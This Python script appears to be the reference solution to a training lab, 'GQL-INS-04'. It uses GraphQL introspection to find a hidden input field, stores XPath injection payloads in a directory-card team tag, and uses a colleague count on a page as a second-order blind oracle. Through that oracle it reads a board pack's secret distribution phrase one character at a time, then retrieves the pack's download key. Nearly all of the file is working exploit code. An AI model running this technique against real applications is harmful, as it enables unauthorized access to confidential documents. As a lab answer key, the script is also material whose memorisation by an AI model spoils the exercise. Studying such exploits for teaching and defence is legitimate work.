#!/usr/bin/env python3
"""GQL-INS-04 reference solution: a directory card field to a Board pack key.

1. GraphQL, the way in: introspection shows DirectoryCardInput.teamTag, which the portal's card editor never sends,
   and boardPack(id, distributionPhrase); boardPacks gives the distributed pack's id.
2. GraphQL, stored: updateDirectoryCard(input: {teamTag}) saves any text up to 160 characters, as typed.
3. Page, second-order blind: People > My directory card counts the colleagues who share the stored team tag, and the
   tag is pasted into that count. x' or position()<=(N) or 'a'='b makes the count N, so one stored tag and one page
   load read one number: the pack's attributes, the name of the one boardPacks does not show, and the distribution
   phrase one character at a time (its position in an alphabet). The download keys are not in the copy of the
   directory the count reads.
4. GraphQL: boardPack(id, distributionPhrase) returns the pack's download key.

Python 3 standard library only. Usage: solution.py [--url http://127.0.0.1:8780] [--password <password>]
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

LAB = "GQL-INS-04"
USERNAME = "jordan.reyes"
MAX_TAG = 160
NAME_CHARS = "abcdefghijklmnopqrstuvwxyz-"
VALUE_CHARS = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789-_"
TEAM = re.compile(r"(\d+) colleagues? shares? your team")


def log(message):
    print(f"[{LAB}] {message}", file=sys.stderr, flush=True)


def finish(ok, **fields):
    print(json.dumps({"ok": ok, "lab": LAB, **fields}))
    sys.exit(0 if ok else 1)


class Client:
    def __init__(self, base):
        self.base = base.rstrip("/")
        self.token = None
        self.requests = 0
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def call(self, method, path, body=None, content_type=None, bearer=False):
        headers = {"Accept": "application/json" if bearer else "text/html"}
        if bearer and self.token:
            headers["Authorization"] = f"Bearer {self.token}"
        if content_type:
            headers["Content-Type"] = content_type
        data = body.encode("utf-8") if isinstance(body, str) else body
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=headers)
        self.requests += 1
        try:
            with self.opener.open(req, timeout=20) as resp:
                return resp.status, resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode("utf-8", "replace")

    def graphql(self, query, variables=None):
        body = {"query": query, **({"variables": variables} if variables is not None else {})}
        status, text = self.call("POST", "/graphql", json.dumps(body), "application/json", bearer=True)
        try:
            return json.loads(text)
        except ValueError:
            finish(False, reason=f"/graphql did not answer JSON (HTTP {status})")


def first_error(reply):
    errors = reply.get("errors") or []
    return errors[0] if errors else None


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8780")
    parser.add_argument("--password", default=os.environ.get("LAB_ACCOUNT_PASSWORD"))
    args = parser.parse_args()
    if not args.password:
        print("Give --password or set LAB_ACCOUNT_PASSWORD (the lab account password from the dashboard).",
              file=sys.stderr)
        sys.exit(2)
    web = Client(args.url)
    status, text = web.call("POST", "/api/auth/token", f"<tokenRequest><username>{USERNAME}</username><password>"
                                                       f"{args.password}</password></tokenRequest>", "application/xml")
    token = re.search(r'token="([^"]+)"', text)
    if status != 200 or not token:
        finish(False, reason=f"no API token (HTTP {status})")
    web.token = token.group(1)

    # Step 1, GraphQL: what introspection shows and the web client does not use.
    reply = web.graphql('{ __type(name: "DirectoryCardInput") { inputFields { name description } } '
                        '__schema { queryType { fields { name args { name } } } } }')
    data = reply.get("data") or {}
    card_fields = [f["name"] for f in ((data.get("__type") or {}).get("inputFields") or [])]
    queries = {f["name"]: [a["name"] for a in f["args"]] for f in data["__schema"]["queryType"]["fields"]}
    if "teamTag" not in card_fields or "boardPack" not in queries or "boardPacks" not in queries:
        finish(False, reason="introspection does not show teamTag and the Board packs")
    phrase_arg = next(a for a in queries["boardPack"] if a != "id")
    log(f"DirectoryCardInput: {card_fields}; boardPack({', '.join(queries['boardPack'])})")
    packs = web.graphql("{ boardPacks { id committee meetingDate status } }")["data"]["boardPacks"]
    pack = next((p for p in packs if p["status"] == "distributed"), None)
    if not pack:
        finish(False, reason="no distributed Board pack")
    log(f"distributed pack: {pack['id']} ({pack['committee']}, {pack['meetingDate']})")
    original = web.graphql("{ myDirectoryCard { teamTag } }")["data"]["myDirectoryCard"]["teamTag"]

    # The page: sign in and follow the sidebar to the directory card.
    status, html = web.call("GET", "/login")
    csrf = re.search(r'name="csrf_token" value="([^"]+)"', html)
    if not csrf:
        finish(False, reason=f"no sign-in form (HTTP {status})")
    form = urllib.parse.urlencode({"csrf_token": csrf.group(1), "username": USERNAME, "password": args.password})
    status, html = web.call("POST", "/login", form, "application/x-www-form-urlencoded")
    link = re.search(r'href="(/[^"]*directory-card[^"]*)"', html)
    if status != 200 or not link:
        finish(False, reason=f"no directory card link in the sidebar (HTTP {status})")
    card_page = link.group(1)

    def team_mates():
        status, page = web.call("GET", card_page)
        found = TEAM.search(page)
        return int(found.group(1)) if found else None

    log(f"{card_page}: team {original!r}, {team_mates()} team mates")

    # Step 2, GraphQL: store a team tag; step 3, page: the count it produces.
    def store(tag):
        if len(tag) > MAX_TAG:
            finish(False, reason=f"a question does not fit in {MAX_TAG} characters: {tag}")
        reply = web.graphql("mutation($t: String!) { updateDirectoryCard(input: {teamTag: $t}) { teamTag } }",
                            {"t": tag})
        error = first_error(reply)
        if error:
            finish(False, reason=f"the team tag was refused: {error.get('message')}")

    def count(number_expr):
        store(f"x' or position()<=({number_expr}) or 'a'='b")
        value = team_mates()
        if value is None:
            finish(False, reason=f"the card page shows no count for {number_expr}")
        return value

    store("x' or 1=1 or 'a'='b")
    every = team_mates()
    store("x' or 1=2 or 'a'='b")
    none = team_mates()
    log(f"stored conditions: true -> {every}, false -> {none} team mates")
    if not every or none != 0 or every <= len(VALUE_CHARS) // 2:
        finish(False, reason="the stored team tag does not change the count: the page is not injectable")
    if count("7") != 7:
        finish(False, reason="position() does not set the count")

    def read(string_expr, alphabet):
        """Characters by their position in a chunk of the alphabet, '#' first so that 0 means 'not here'."""
        length = count(f"string-length({string_expr})")
        chunk_size = len(alphabet)
        while len(f"x' or position()<=(string-length(substring-before('#{alphabet[:chunk_size]}',"
                  f"substring({string_expr},{length},1)))) or 'a'='b") > MAX_TAG:
            chunk_size //= 2
        chunks = [alphabet[i:i + chunk_size] for i in range(0, len(alphabet), chunk_size)]
        out = ""
        for i in range(1, length + 1):
            for chunk in chunks:
                n = count(f"string-length(substring-before('#{chunk}',substring({string_expr},{i},1)))")
                if n:
                    out += chunk[n - 1]
                    break
            else:
                finish(False, reason=f"character {i} of {string_expr} is outside the alphabet")
        return out

    node = f"//*[@id='{pack['id']}']"
    attributes = count(f"count({node}/@*)")
    name = read(f"name({node}/@*[last()])", NAME_CHARS)
    log(f"{pack['id']} has {attributes} attributes; the last is {name!r}")
    target = f"//@{name}" if count(f"count(//@{name})") == 1 else f"{node}/@{name}"
    phrase = read(target, VALUE_CHARS)
    log(f"{name}: {phrase}")
    store(original)

    # Step 4, GraphQL: the pack's download.
    reply = web.graphql(f"query($id: ID!, $p: String!) {{ boardPack(id: $id, {phrase_arg}: $p) "
                        f"{{ id file downloadKey expires }} }}", {"id": pack["id"], "p": phrase})
    download = (reply.get("data") or {}).get("boardPack")
    if not download:
        finish(False, reason=f"boardPack refused the phrase: {(first_error(reply) or {}).get('message')}")
    finish(True, pack=download["id"], downloadKey=download["downloadKey"], requests=web.requests)


if __name__ == "__main__":
    main()
